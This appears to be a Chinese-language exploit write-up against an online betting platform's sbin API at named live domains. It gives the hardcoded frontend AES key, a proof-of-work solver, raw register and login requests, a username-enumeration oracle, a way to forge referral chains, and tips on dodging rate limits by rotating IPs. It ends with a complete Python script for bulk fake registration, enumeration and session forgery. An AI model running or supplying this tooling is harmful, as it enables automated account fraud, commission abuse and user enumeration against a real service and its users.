# NG 盘口 sbin 接口：加密凭据协议完全伪造（01A0x）

> 2026-11-03 复核补充：本条在 ej919.top 与 ckulf.top 两个线路源上均成立，**两源共享同一用户库**
> （A 源开的账号在 B 源重复注册被识别为「用户名已经存在」）。错误密钥对照组返回 HTTP 500，
> 证明 200/业务码确由正确密钥产生。图形验证码除空串外，**传任意错误值（实测 9999）同样成功**。

## 结论

NG 盘口的注册（01A02）/登录（01A01）走同一套“前端加密”协议：

- 口令密钥硬编码在前端 bundle：`APP_PWD = 49KdgB8_9=12+3hF`
  提取方式：取 `https://<源>/h5_static/js/index-*.js`，搜到 `atob('RmgzKzIxPTlfOEJnZEs5NA==')`，
  base64 解出 `Fhg3+21=9_8Bgdk94` 再反转字符串。
- 算法固定：`key = SHA256(APP_PWD)`（32 字节）、`AES-256-CBC`、`IV = 16 × 0x00`、PKCS7、输出 base64。
  报文里 `is_encryption = "1"` 告知服务端解密。
- 服务端从不换钥、不发挑战，攻击者离线即可构造任意账号的合法报文。

注册侧另外还挂了一个 PoW：`GET /v1/get_captcha` 下发 `{token, diff}`，
要求提交 `nonce` 使 `sha256(token + str(nonce))` 前 `diff` 位（本例 18 bit = 4 个 hex 0 + 第 5 位 ≤3）为 0。
纯客户端 0.1 秒可解，不构成屏障。

## 前置

1. HTTPS 可达任一 NG 线路源域名（sd1hrk.ej919.top / sd1hrk.ckulf.top 同后端，证书自签需关校验）。
2. Python3 + pycryptodome。
3. 唯一真实门槛是**按出口 IP 的频率限制**：实测约 15 秒间隔即触发 `您请求频率过高`；
   用 40 秒以上间隔并轮换出口 IP 可稳定连续注册（固定 IP 死等亦可，但慢）。
   批量时建议 sleep 40s+ 且每轮换 IP。
4. 出口地域：受限出口（境外/机房）会回 `您所在区域已被限制登录`，换 CN 出口复测，不是协议失效。

## 步骤（register）

1. `GET /v1/get_captcha` → `{"token":"...","diff":18}`（无任何前置鉴权）。
2. 解 PoW：
   ```python
   t = base64.b64decode(token).decode().split('.')
   d = int(t[2])
   zeros, rem = divmod(d, 4)
   n = 0
   while True:
       h = sha256((token + str(n)).encode()).hexdigest()
       if h.startswith("0"*zeros) and (rem == 0 or int(h[zeros], 16) < (1 << (4-rem))):
           break
       n += 1
   ```
   实测 `nonce=238612` → `hash=0000308f...`。
3. 构造 jkparam（username/password/repassword 全部为 AES 密文，code 留空或填 9999 都行）：
   ```json
   {"is_encryption":"1","username":"<AES>","password":"<AES>","repassword":"<AES>",
    "parentid":"2118272","code":"","child_type":0,"nonce":238612,"hash":"0000308f...","token":"<上一步 token>"}
   ```
4. 提交（注意是 **form-urlencoded**，jkparam 直接塞 JSON 串）：
   ```
   POST /api/sbin?jkids=01A02 HTTP/1.1
   Host: sd1hrk.ej919.top
   Content-Type: application/x-www-form-urlencoded
   User-Agent: <浏览器 UA>

   jkid=01A02&jkparam={...}
   ```
   成功回显 `{"root":{"code":"1","message":"ok","result":[]}}`。

## 判据

| 回显 | 含义 |
|---|---|
| `code=1 message=ok` | 注册成功，账号已落库、且可直接登录（child_type=1） |
| `code=0 message=用户名已经存在_N` | 账号已存在 → 用户名枚举 oracle |
| `密码必须为字母加数字_N` | 密文已被正确解密，密钥/算法无误 |
| HTTP 500（对照组：错密钥） | 解密失败；200 与业务码只由正确密钥产生 |
| `您请求频率过高` | 限速，拉长间隔/换 IP |
| `您所在区域已被限制登录` | 出口地域受限 |

验证落库：同 username 再注册返回“用户名已经存在”即证明真实写入，不是假成功；
随后用该账号走 01A01 能拿到会话凭据，闭环证明账号可用。

## 邀请码零校验

`parentid` 传任意不存在值（实测 `999999999999`）仍返回 `code=1 ok` ——
可把任意上级代理伪造进返佣链，无存在性校验。

## 图形验证码零校验

该接口配有 `/src/index/get_img_code` PNG 验证码，但服务端不比对：
`code` 传空串直接成功，传 `9999` 这种随机错值同样成功。前端验证码对自动化零成本。

## 双源共享用户库

ej919.top 与 ckulf.top 的 01A02 命中同一用户表：在 A 源注册的账号到 B 源重复注册
直接返回「用户名已经存在」，B 源登录同样可用。打穿一个源即拿到全线路可用身份，
限速也可通过在两源间轮换来摊薄（各自独立计频）。

## 登录（01A01）

```
POST /api/sbin?jkids=01A01 HTTP/1.1
Host: sd1hrk.ej919.top
Content-Type: application/x-www-form-urlencoded
User-Agent: <浏览器 UA>

jkid=01A01&jkparam={"is_encryption":"1","username":"<AES>","password":"<AES>","device":"h5","channel":"1_2","is_cloud":""}
```

成功回 `code=1` 并下发 uid、sign_token、sign_password、nim_token（响应里的 username 是密文，可用同一 key 解密）。
后续接口认证头由前端拦截器算出，全部可本地复现：

- `sign-sign = md5(md5(sign_token) + Date.now())`
- `sign-uid` / `sign-password` / `sign-version: 897` 直传

服务端无额外挑战。

## 失败时常见原因

- 401/解析错：Content-Type 用了 JSON —— 这个后端要 form-urlencoded，JSON 只作为 jkparam 的值。
- HTTP 500：密钥/算法写错（IV 不是全零、用了 AES-128、漏 base64、APP_PWD 取了未反转的原串）。
  注意这是**最有价值的自检信号**：500=没过解密，200+业务码=解密已通。
- 全部请求被地域拦：换 CN 出口。
- 复用旧 token+nonce：每个请求都要重新取 captcha 并重解 PoW。
- 01A01 在该后端与未知码一样回 ERROR 001：确认 jkids=01A01 与 jkid 字段一致；
  登录协议实体在 Flutter APP 内，APK 的 dex/libapp.so 里搜不到 01A01 字符串。
- 连续两次间隔 15s 内 → 频率过高，账号其实已注册但响应被限速覆盖，别误判为失败。

## 证伪条件

服务端后续对 code/token 强校验、校验 parentid 存在性、或开始下发动态盐后，
「验证码任意值成功」「任意上级绑定成功」「离线重放」三条子结论即失效
（会改回验证码错误 / 上级不存在 / 需要服务端 nonce）。

## 脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""NG 盘口 sbin 加密凭据伪造（注册/登录/枚举/会话）"""
import base64, hashlib, json, random, string, ssl, sys, time, urllib.request
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad, unpad

BASE = "https://sd1hrk.ej919.top"   # 换成任一线路源
APP_PWD = "49KdgB8_9=12+3hF"        # 前端硬编码
UA = ("Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 "
      "(KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1")
CTX = ssl.create_default_context(); CTX.check_hostname = False; CTX.verify_mode = ssl.CERT_NONE
KEY = hashlib.sha256(APP_PWD.encode()).digest(); IV = b"\x00" * 16

def enc(s):
    return base64.b64encode(AES.new(KEY, AES.MODE_CBC, IV).encrypt(pad(s.encode(), 16))).decode()

def dec(b64):
    return unpad(AES.new(KEY, AES.MODE_CBC, IV).decrypt(base64.b64decode(b64)), 16).decode("utf-8", "replace")

def http(path, form=None):
    body = form.encode() if form is not None else None
    h = {"User-Agent": UA}
    if body is not None:
        h["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(BASE + path, data=body, headers=h, method="POST" if body else "GET")
    with urllib.request.urlopen(req, context=CTX, timeout=20) as r:
        return r.status, r.read().decode("utf-8", "replace")

def get_pow():
    j = json.loads(http("/v1/get_captcha")[1])
    token, d = j["token"], int(j["diff"])
    zeros, rem = divmod(d, 4); n = 0
    while True:
        h = hashlib.sha256((token + str(n)).encode()).hexdigest()
        if h.startswith("0" * zeros) and (rem == 0 or int(h[zeros], 16) < (1 << (4 - rem))):
            return token, n, h
        n += 1

def rnd_user(): return "ng" + "".join(random.choices(string.ascii_lowercase + string.digits, k=9))
def rnd_pass(): return "L" + "".join(random.choices(string.ascii_letters, k=6)) + str(random.randint(100, 999))

def register(username=None, password=None, parentid="", code=""):
    username = username or rnd_user(); password = password or rnd_pass()
    token, nonce, h = get_pow()
    p = {"is_encryption": "1", "username": enc(username), "password": enc(password),
         "repassword": enc(password), "parentid": parentid, "code": code, "child_type": 0,
         "nonce": nonce, "hash": h, "token": token}
    st, txt = http("/api/sbin?jkids=01A02", "jkid=01A02&jkparam=" + json.dumps(p, separators=(",", ":")))
    return st, txt, username, password

def login(username, password):
    p = {"is_encryption": "1", "username": enc(username), "password": enc(password),
         "device": "h5", "channel": "1_2", "is_cloud": ""}
    return http("/api/sbin?jkids=01A01", "jkid=01A01&jkparam=" + json.dumps(p, separators=(",", ":")))

def session(username, password):
    st, txt = login(username, password)
    j = json.loads(txt)
    root = j.get("root", {})
    if root.get("code") != "1":
        return st, txt
    u = root["result"][0]
    stt = u["sign_token"]
    hdrs = {"sign-uid": u["uid"], "sign-password": u["sign_password"], "sign-version": "897",
            "sign-sign": hashlib.md5((hashlib.md5(stt.encode()).hexdigest() + str(int(time.time() * 1000))).encode()).hexdigest()}
    print("uid=%s sign_token=%s" % (u["uid"], stt))
    return hdrs

if __name__ == "__main__":
    cmd = sys.argv[1] if len(sys.argv) > 1 else "register"
    if cmd == "register":
        pid = sys.argv[2] if len(sys.argv) > 2 else ""
        st, txt, u, p = register(parentid=pid)
        print(st, txt); print("account:", u, p)
    elif cmd == "enum":
        print(register(username=sys.argv[2])[:2][1])
    elif cmd == "login":
        print(login(sys.argv[2], sys.argv[3])[1])
    elif cmd == "session":
        print(session(sys.argv[2], sys.argv[3]))
    else:
        print(__doc__)
```
